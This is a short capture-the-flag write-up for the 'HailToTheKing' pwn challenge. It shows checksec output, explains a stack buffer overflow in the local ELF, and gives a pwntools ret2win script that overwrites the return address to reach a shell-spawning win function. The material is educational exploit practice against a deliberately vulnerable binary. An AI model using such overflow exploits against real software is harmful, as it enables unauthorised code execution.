# HailToTheKing

A pwn challenge where we are provided an ELF.

```sh
(virenv) andrei2308@andrei2308:~/ctf-ism/work/91_king$ file HailToTheKing
HailToTheKing: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=60b3cd19eaae480b2ad7f65ecf8674f7a07ee0cf, for GNU/Linux 3.2.0, stripped
(virenv) andrei2308@andrei2308:~/ctf-ism/work/91_king$ ./HailToTheKing
what's your name, challenger?
dwadwa
hi, dwadwa

```

64bit ELF, it takes our input and simply prints it back. Let's check what protections are present on the binary

```sh
(virenv) andrei2308@andrei2308:~/ctf-ism/work/91_king$ checksec --file HailToTheKing
[*] '/home/andrei2308/ctf-ism/work/91_king/HailToTheKing'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
```

Breakdown

- no canary so we can smash the stack directly
- Partial RELRO so we can overwrite GOT entries
- No PIE so addresses are fixed 

Decompiling the ELF

![alt text](image.png)

In a buffer of 64 it reads 0x100 bytes, a clear buffer overflow. We also have a win function

![alt text](image-1.png)

that spawns a shell so all we need to do is to jump there. Due to no PIE we already have the address we need to jump to.

Buffer is at `$rbp - 0x40` so the payload needs to:

- fill 0x40 bytes until it hits $rbp
- fill 0x8 bytes to overwrite $rbp and get to $rip (the ret address of the func)
- overwrite $rip with the address of the win func

The solver script

```python
from pwn import *

r = process('./HailToTheKing')
context.arch = 'amd64'
context.log_level = 'info'

payload = b'a' * 0x40 + b'b' * 8 + p64(0x4011B6)
r.sendlineafter(b'?', payload)
r.interactive()
```
Running it will spawn a shell and we get the flag
